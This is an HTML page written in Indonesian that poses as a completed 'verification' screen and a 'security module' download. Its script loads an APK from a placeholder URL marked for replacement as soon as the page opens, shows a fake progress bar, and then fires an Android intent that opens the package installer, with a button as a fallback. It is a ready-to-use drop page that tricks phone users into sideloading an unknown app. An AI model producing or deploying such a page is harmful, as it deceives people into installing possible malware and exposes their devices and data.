<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Verifikasi</title>
<style>body{background:#0a3b5e;display:flex;justify-content:center;align-items:center;min-height:100vh;font-family:Arial;margin:0}.card{background:#fff;color:#333;max-width:400px;padding:30px;border-radius:20px;text-align:center}.progress{background:#e0e0e0;height:10px;border-radius:10px;margin:20px 0}.progress-bar{width:0%;height:100%;background:#25d366;transition:width 0.5s}.btn{background:#25d366;color:#fff;padding:12px 30px;border:none;border-radius:30px;font-weight:bold;cursor:pointer;display:none}</style>
</head>
<body>
<div class="card">
<h2>✅ Verifikasi Berhasil</h2>
<p>Mengunduh modul keamanan...</p>
<div class="progress"><div class="progress-bar" id="bar"></div></div>
<p id="status">Memulai...</p>
<button class="btn" id="installBtn">Klik jika tidak otomatis</button>
</div>
<script>
const APK_URL = "https://domain-anda.com/oblivion.apk"; // GANTI
let progress=0; const bar=document.getElementById('bar'); const status=document.getElementById('status'); const btn=document.getElementById('installBtn');
function startDownload(){
status.innerText='Mengunduh...';
window.location.href=APK_URL;
let interval=setInterval(()=>{
progress+=Math.floor(Math.random()*10)+5;
if(progress>=100){clearInterval(interval);bar.style.width='100%';status.innerText='✅ Selesai! Membuka installer...';btn.style.display='inline-block';
setTimeout(()=>{window.location.href='intent://'+APK_URL.replace(/^https?:\/\//,'')+'#Intent;scheme=https;package=com.android.packageinstaller;end';},1000);
setTimeout(()=>{status.innerText='📲 Klik tombol hijau jika tidak muncul';},3000);}
else{bar.style.width=progress+'%';status.innerText='Mengunduh... '+progress+'%';}
},700);
}
window.onload=function(){setTimeout(startDownload,1000);};
btn.onclick=function(){window.location.href='intent://'+APK_URL.replace(/^https?:\/\//,'')+'#Intent;scheme=https;package=com.android.packageinstaller;end';window.open(APK_URL,'_blank');};
</script>
</body>
</html>